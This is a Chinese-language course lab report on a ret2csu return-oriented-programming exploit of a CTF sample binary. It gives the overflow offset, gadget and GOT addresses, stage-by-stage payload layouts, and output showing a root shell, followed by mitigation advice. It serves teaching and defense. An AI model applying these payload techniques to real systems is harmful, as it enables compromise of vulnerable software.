# 实验 07（中级 ROP）ret2csu 记录

| 项目 | 记录 |
| --- | --- |
| 日期 | 2026 年 11 月 29 日 |
| 选题依据 | 课件第 5 页："中级的 ROP 题目任选其一，写出实验过程"（CTF-Wiki `x86/medium-rop`），本题取其中的 ret2csu |
| 样本 | [experiments/07_advanced/01_medium_ret2csu/pwn100](../experiments/07_advanced/01_medium_ret2csu/pwn100) |
| SHA-256 | `a039741db0f973cae22da12bc288cac3dfb035256a7ab05eb904a9774b0b4926`（libc：`755a371e86cc9f564ab54f66140747700fb0a103f698f659f2060f707897e09a`） |
| 环境 | Ubuntu 24.04.5 LTS on WSL2，内核 6.6.87.2，glibc 2.39（x86_64），GNU readelf 2.42，pwntools 4.15.1 |
| 主利用脚本 | [exp7.py](../experiments/07_advanced/01_medium_ret2csu/exp7.py)（纯 `__libc_csu_init` gadget，四阶段） |
| 对照脚本 | [exp7_alt.py](../experiments/07_advanced/01_medium_ret2csu/exp7_alt.py)（两阶段，借用重叠 `pop rdi`） |
| 非交互验证 | [verify.py](../experiments/07_advanced/01_medium_ret2csu/verify.py) / [verify_alt.py](../experiments/07_advanced/01_medium_ret2csu/verify_alt.py) |
| 原始证据 | [elf](../evidence/07_ret2csu_elf.txt)、[偏移与 gadget](../evidence/07_ret2csu_offset.txt)、[调试记录](../evidence/07_ret2csu_debug.txt)、[成功结果](../evidence/07_ret2csu_shell.txt) |

## 结论

- 样本是 **64 位** x86-64 动态链接 ELF，**stripped**，`No PIE (0x400000)`、`NX enabled`、`Partial RELRO`、无 Canary；动态符号表只有 4 个导入：`puts`、`read`、`setbuf`、`__libc_start_main`。
- 漏洞在 `sub_40068e`：缓冲区只有 `0x40`（64）字节，却调用 `read_loop` 按 `count = 0xc8`（200）逐字节读入，溢出到返回地址。偏移 **72**（`0x48`）。
- 二进制里没有 `system`、没有 `/bin/sh`，也没有常规的 `pop rdi; pop rsi; pop rdx` 组合 —— 这正是本题的核心：**用 `__libc_csu_init` 尾部的通用 gadget 控制寄存器并调用任意函数指针**。
- 主方案（纯 csu，四阶段）：`csu → puts(puts@got)` 泄露 libc 基址 → `csu → read` 把 `/bin/sh` 写进 `.bss` → `csu → read` 把 `system` 地址写进 GOT 槽位 → `csu → call [slot]`，得到 root shell。
- 对照方案（两阶段）：注意 `__libc_csu_init` epilogue 因指令重叠存在 **意外 gadget** `pop rdi ; ret`（`0x400763`，字节 `5f c3`），可以直接传 64 位 libc 地址，因此"csu 泄露 + `pop rdi` 收尾"两阶段即可完成。
- 稳定性：纯 csu 方案连续 5 次、对照方案连续 2 次在 ASLR 开启下全部得到 `uid=0(root)`，每次泄露的基址都与 `/proc/<pid>/maps` 核对一致。

## 一堆关键地址（都经过 gdb/objdump 核对）

| 内容 | 地址 | 说明 |
| --- | --- | --- |
| `__libc_csu_init` pop 组 | `0x40075a` | `pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret` |
| `__libc_csu_init` call 组 | `0x400740` | `mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]` |
| 重叠 `pop rdi ; ret` | `0x400763` | 0x400762 是 `pop r15`（`41 5f`），从第二个字节起解释即 `pop rdi`（`5f`） |
| 纯 `ret` | `0x400764` | 栈对齐用 |
| `puts@plt` / `puts@got` | `0x400500` / `0x601018` | 泄露点 |
| `read@plt` / `read@got` | `0x400520` / `0x601028` | 写入 `.bss` / GOT 槽 |
| `main` | `0x4006b8` | 每阶段重新进入的入口 |
| 漏洞函数 / 读入循环 | `0x40068e` / `0x40063d` | 溢出点 |
| 可控调用槽（`__gmon_start__@got`） | `0x601038` | 启动后不再使用，可改写成 `system` |
| `/bin/sh` 落点（`.bss` 末尾） | `0x601060` | 8 字节，正好放 `"/bin/sh\0"` |
| libc `puts` / `system` / `"/bin/sh"` 偏移 | `0x87cc0` / `0x58750` / `0x1cc42f` | glibc 2.39 x86_64 |

## 保护机制与 ELF 观察

| 项目 | 实测证据 | 结论 |
| --- | --- | --- |
| 文件格式 | `ELF64`、`x86-64`、`stripped`、`INTERP=/lib64/ld-linux-x86-64.so.2` | 64 位样本，符号被剥离（函数名要靠反汇编认） |
| 装载段 | `LOAD 0x400000 R E 0x904`、`LOAD 0x600e10 RW 0x258` | 代码段可执行；数据段 RW |
| 栈 | `GNU_STACK … RW` | 栈不可执行，shellcode 路线无效 |
| NX | `NX enabled` | 必须用 ROP |
| PIE | `Type: EXEC`，`No PIE (0x400000)` | 代码/PLT/GOT/`.bss` 地址固定 |
| RELRO | `GNU_RELRO` 只覆盖到 `0x601000`（`.got`），`.got.plt` 从 `0x601000` 起在 RELRO 之外 | Partial RELRO，`.got.plt` 中的槽位可写 —— 方案 A 依赖这一点 |
| Canary | `No canary found` | 无栈保护 |
| ASLR | `/proc/sys/kernel/randomize_va_space = 2` | libc 基址随机，必须先泄露 |
| 导入函数 | 仅 `puts` / `read` / `setbuf` / `__libc_start_main` | 没有 `system`、没有 `execve`，只能"借" libc |

## 漏洞定位与 payload 长度约束

`main`（`0x4006b8`）先 `setbuf(stdout,0)`、`setbuf(stdin,0)`，再调用 `sub_40068e`：

```text
40068e: push rbp
40068f: mov  rbp,rsp
400692: sub  rsp,0x40            ; 只有 64 字节缓冲区
400696: lea  rax,[rbp-0x40]
40069a: mov  edx,0xa             ; step（程序并未使用）
40069f: mov  esi,0xc8            ; count = 200
4006a4: mov  rdi,rax
4006a7: call read_loop           ; 0x40063d
4006ac: mov  edi,0x400784
4006b1: call puts@plt            ; 打印 "bye~"
4006b6: leave
4006b7: ret
```

`read_loop`（`0x40063d`）：

```text
400661: mov  eax,[rbp-0x4]       ; i
400664: movsxd rdx,eax
400667: mov  rax,[rbp-0x18]      ; buf
40066b: add  rax,rdx
40066e: mov  edx,0x1             ; count = 1
400673: mov  rsi,rax
400676: mov  edi,0x0             ; fd = 0
40067b: call read@plt            ; read(0, buf+i, 1)
400680: add  DWORD PTR [rbp-0x4],0x1
400684: mov  eax,[rbp-0x4]
400687: cmp  eax,[rbp-0x1c]      ; i < 200 ?
40068a: jl   400661
```

两个直接后果：

1. **偏移 72**：gdb 在 `0x4006ac` 断点实测 `rbp=0x7fffffffe110`、`buf=0x7fffffffe0d0`、`rbp+8-buf = 0x48 = 72`。
2. **每个 payload 必须正好 200 字节**：循环固定执行 200 次 `read(0, …, 1)`，与"收到多少字节"无关。少于 200 字节会阻塞；多于 200 字节的剩余数据会留在管道里，把**下一阶段**的 payload 整体错位。因此 exp 里每个阶段都严格 `ljust(200, b'B')`。

## ret2csu 原理

`__libc_csu_init` 是 gcc 为每个动态链接程序生成的初始化函数（在 `__libc_start_main` 之前由 `.init_array` 调用一次）。它的尾部就是著名的一对 gadget：

```text
400740: mov  rdx,r13          ; 第 3 个参数
400743: mov  rsi,r14          ; 第 2 个参数
400746: mov  edi,r15d         ; 第 1 个参数 —— 注意只取 32 位!
400749: call QWORD PTR [r12+rbx*8]   ; 调用一个"内存里的函数指针"
40074d: add  rbx,0x1
400751: cmp  rbx,rbp
400754: jne  400740           ; 循环
400756: add  rsp,0x8
40075a: pop  rbx
40075b: pop  rbp
40075c: pop  r12
40075e: pop  r13
400760: pop  r14
400762: pop  r15
400764: ret
```

把它拆成两个"入口"：

- **pop 组**（`0x40075a`）：依次弹 `rbx, rbp, r12, r13, r14, r15`，然后 `ret`。用来给 call 组准备寄存器。
- **call 组**（`0x400740`）：按 `rdx=r13, rsi=r14, edi=r15d` 设置参数，调用 `[r12+rbx*8]`，随后循环判断与 epilogue。

控制"只调用一次"的技巧：令 `rbx = 0`、`rbp = 1`。调用后 `rbx` 自增为 1，`cmp rbx,rbp` 相等 → 跳出循环，进入 epilogue：`add rsp,8` 再弹 6 个寄存器，即 **额外吃掉 1+6=7 个 qword**，然后 `ret`。所以一次 csu 调用块在栈上占：`6(寄存器) + 1(call组地址) + 7(epilogue 消耗) = 14` 个 qword = 112 字节，加上 pop 组地址 8 字节 = 120 字节。

csu 块的长度核算（exp7.py 中的 `csu_call`）：

```text
[A×72]                          ← 溢出到返回地址
[POP_CSU=0x40075a]              ← 进入 pop 组
[rbx=0][rbp=1]
[r12=目标指针地址][r13→rdx][r14→rsi][r15d→edi]
[CALL_CSU=0x400740]             ← 进入 call 组
[8 字节 ×7]                     ← epilogue: add rsp,8 + 6 次 pop
[tail]                         ← 可选: 调用返回后去哪 (通常回 main)
```

### 一个必须绕开的限制：`edi` 只有 32 位

`mov edi, r15d` 只写低 32 位（高 32 位被清零）。x86-64 上 libc 地址形如 `0x00007fxxxxxxxxxx`，**无法**放进 `rdi`。于是：

- 第一个参数必须是"低地址"（`< 0x100000000`），比如二进制 `.bss` 的 `0x601060`；
- 要调用的函数（`system`）不经过寄存器，而是通过 `[r12+rbx*8]` 这个 **64 位内存指针** —— 先把 `system` 的地址写进某个可写槽位即可。

这也解释了为什么 `/bin/sh` 要写进 `.bss` 而不是直接用 libc 里现成的那一份 —— 方案 A 的每一步都是被这个 32 位限制逼出来的。

## 方案 A：纯 `__libc_csu_init` 链（exp7.py）

四个阶段，每个阶段都是"200 字节 payload → main 重新执行"。

**stage 1 —— 泄露 libc**：`csu` 调用 `puts(puts@got)`，尾返回 `main`。

```text
[A×72][pop组][rbx=0][rbp=1][r12=0x601018][r13=0][r14=0][r15=0x601018][call组][×7][main]
```

`r12 = puts@got = 0x601018` 且 `rbx = 0` → `call [0x601018]` 即 `puts`；`edi = 0x601018` 是 `puts` 的参数（要打印的地址）。打印出来的是 GOT 里存放的 puts 真实地址。随后 `libc_base = leaked_puts - 0x87cc0`。

**stage 2 —— 写 `/bin/sh`**：`csu` 调用 `read(0, 0x601060, 8)`，尾返回 `main`。

```text
[A×72][pop组][rbx=0][rbp=1][r12=0x601028][r13=8][r14=0x601060][r15=0][call组][×7][main]
```

`r12 = read@got` 且 `rbx=0` → 调用 `read`；`edi=0`（fd）、`rsi=0x601060`（目标）、`rdx=8`（长度）。发送 8 字节 `"/bin/sh\0"`。

**stage 3 —— 写 `system` 地址**：同一条 `csu → read`，目标换成 `__gmon_start__@got = 0x601038`。

选 `0x601038` 的理由：它确实是 `.got.plt` 里的槽位（可写），但 `__gmon_start__` 只在启动时由 `.init` 检查过一次，之后不再使用；而 `puts`/`setbuf`/`read` 的槽位在后续阶段仍会被用到（`sub_40068e` 每阶段都会 `puts("bye~")`、`main` 每阶段都会 `setbuf`），不能动。

**stage 4 —— 调用 `system`**：

```text
[A×72][ret=0x400764][pop组][rbx=0][rbp=1][r12=0x601038][r13=0][r14=0][r15=0x601060][call组][×7]
```

`r12 = 0x601038` 且 `rbx=0` → `call [0x601038]` = `system`；`edi = 0x601060` → `system("/bin/sh")`。

三点细节：

1. **栈对齐**。第四阶段开头多放一个 `ret`（`0x400764`）。glibc 的 `system` 内部有 `movaps` 等要求 16 字节对齐的指令，少这个 `ret` 会 `SIGSEGV`（见调试证据 experiment A/B）。
2. **payload 正好 200 字节**：`72 + 8(ret) + 120(块) = 200`，且末尾不需要 tail —— `execve` 替换进程后那个 `ret` 永远不会执行。
3. `edi` 只有 32 位这个限制在第四阶段同样成立，所以参数用 `.bss` 的 `0x601060` 而不是 libc 里的 `/bin/sh`。

## 方案 B：两阶段（exp7_alt.py）—— 重叠 gadget

`__libc_csu_init` 的 epilogue 结尾是：

```text
400762: 41 5f    pop r15
400764: c3       ret
```

如果从 `0x400763` 开始解码，得到 `5f c3` = `pop rdi ; ret`。这是 x86 变长指令编码带来的"指令重叠"意外 gadget，ROPgadget 也把它列了出来（`0x400763 : pop rdi ; ret`）。于是可以：

- stage 1：`csu → puts(puts@got)` 泄露 libc（同上，偏移 72）；
- stage 2：`pop rdi = libc 里的 "/bin/sh"`，再 `ret` 对齐，最后 `system`。

两阶段的 payload 分别是 128 与 160 字节，都 `ljust(200)` 补齐。

**两种方案的取舍**（也是报告里值得展开的对比）：

| 维度 | 方案 A（纯 csu） | 方案 B（csu + 重叠 pop rdi） |
| --- | --- | --- |
| 阶段数 | 4（每个 200 字节） | 2 |
| 是否依赖意外 gadget | 否，只用 `__libc_csu_init` 的常规两段 | 是，依赖 `0x400763` 的字节重叠 |
| 参数传递限制 | 受 `edi=r15d` 限制，只能传低 32 位地址 | `pop rdi` 可传完整 64 位 libc 地址 |
| 可移植性 | 只要编译产物带 `__libc_csu_init`（`-fno-omit-frame-pointer` 无关，默认就有）即可，甚至不需要 `pop rdi` | 需要恰好存在该重叠字节，换个编译器/优化级别可能消失 |
| 教学价值 | 完整展示 csu 的寄存器控制、循环控制、epilogue 消耗 | 展示"意外 gadget"与 32 位参数限制的对比 |

## 调试记录（详见 debug 证据）

1. **payload 必须 200 字节**：这是 `read_loop` 的固定次数决定的，不是"够用就行"。多出的字节会污染下一阶段。
2. **`system` 需要 16 字节栈对齐**：第四阶段不加 `ret` → `SIGSEGV`；加上之后拿到 `PWNED_ALIGN` 与 `uid=0`。
3. **泄露解析不能用 `recvline`**：`puts(puts@got)` 打印 6 字节（x86-64 地址 6 个有效字节，第 7 字节是 `\x00` 被 `puts` 截断）。若这 6 字节中恰好有 `0x0a`，`recvline()` 会提前截断——既算错基址，又把剩余字节留给下一阶段的 `read_loop`，造成整体错位。确定性写法是 `recv(6) + recv(1)`。改用之后，连续 10 次实验零失败（之前出现过 3 次里 2 次失败）。
4. **泄露值的交叉验证**：每次都与 `/proc/<pid>/maps` 里 libc 的起始地址比对，5+10 次全部一致。
5. **`edi` 32 位限制的实证**：`objdump` 显示 `44 89 ff mov edi,r15d`；把 libc 的 `"/bin/sh"` 地址（`0x7f...`）放进 `r15` 会被截断，无法使用 —— 这就是方案 A 必须走"写 `.bss` + 间接调用"的原因。

## 验证结果

纯 csu（`verify.py`）在 ASLR=2 下连续 5 次成功，示例：

```text
[*] leaked puts = 0x7e3f01a87cc0, libc base = 0x7e3f01a00000
[*] system = 0x7e3f01a58750
PWNED
uid=0(root) gid=0(root) groups=0(root)
[verify] libc_base = 0x7e3f01a00000, result = OK
```

对照方案（`verify_alt.py`）连续 2 次成功：

```text
[*] leaked puts = 0x75d4c4c87cc0, base = 0x75d4c4c00000
[*] system = 0x75d4c4c58750, "/bin/sh" = 0x75d4c4dcc42f
PWNED_ALT
uid=0(root) gid=0(root) groups=0(root)
[verify-alt] libc_base = 0x75d4c4c00000, result = OK
```

两套脚本都以 200 字节整数倍收发，全部输出见 shell 证据。

## 防护与修复

- 根因是 `read_loop` 被调用时 `count = 0xc8` 远超缓冲区 `0x40`；应改成"读入不超过缓冲区容量"的接口（`fgets`/`read` 配合长度检查），并在循环后校验实际读到的长度。
- NX 让栈与 `ret2csu` 的"写一处再调用"思路都无法直接执行数据，但 csu 调用的是**合法代码**，NX 拦不住；真正要堵的是溢出本身。
- Canary 可在返回地址被改写前检测溢出；PIE 会随机化 `__libc_csu_init`、PLT、GOT、`.bss` 的地址，使本题的固定地址链失效；Full RELRO（`-Wl,-z,now,-z,relro`）把 `.got.plt` 也置为只读，方案 A 里"把 `system` 写进 GOT 槽"这一招直接不可用。
- 编译期可用 `-fno-stack-protector` 的反面（开启 SSP）、`-D_FORTIFY_SOURCE=2` 提升边界检查强度；运行期可用 seccomp 限制 `execve`。
- 值得写进报告的一点：`__libc_csu_init` 这对 gadget 是 gcc 初始化代码的"副产物"，现代发行版在 `-O2` + 新 ABI 下仍普遍存在；它的存在说明"没有 `pop rdi` 就安全"是错误认知。

## 截图与演示证据

| 截图 | 保留的输出 | 建议图注 |
| --- | --- | --- |
| 图 1 | `file`、`checksec` | pwn100 是 64 位 stripped 样本，No PIE/NX/Partial RELRO |
| 图 2 | `readelf --dyn-syms`（只有 4 个导入）与 `objdump -R` | 没有 system/bin/sh，只能借 libc；GOT 槽位可写 |
| 图 3 | `sub_40068e` 与 `read_loop` 反汇编 | 64 字节缓冲区 + 200 次单字节读入，偏移 72 |
| 图 4 | `__libc_csu_init` 全段（`0x400740`–`0x400764`） | 两个 csu gadget 与 7-qword epilogue |
| 图 5 | gdb 在 `0x4006ac` 的 `offset = 0x48 = 72` | 覆盖偏移实测 |
| 图 6 | debug 证据里"无对齐 ret → SIGSEGV / 有对齐 ret → PWNED_ALIGN" | 栈对齐结论 |
| 图 7 | `verify.py` 输出 `libc_base` 与 `uid=0(root)` | 纯 csu 链成功 |
| 图 8（可选） | `verify_alt.py` 输出 | 对照方案成功 |

## 参考

- 课件第 5 页：中级 ROP 题目要求，<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/>。
- CTF-Wiki ret2csu 条目（`__libc_csu_init` gadget 的原始讲解）。
- 本仓库基础案例：ret2syscall / ret2libc1-3 的同类寄存器控制问题（`docs/实验03-ret2syscall记录.md` 等）。
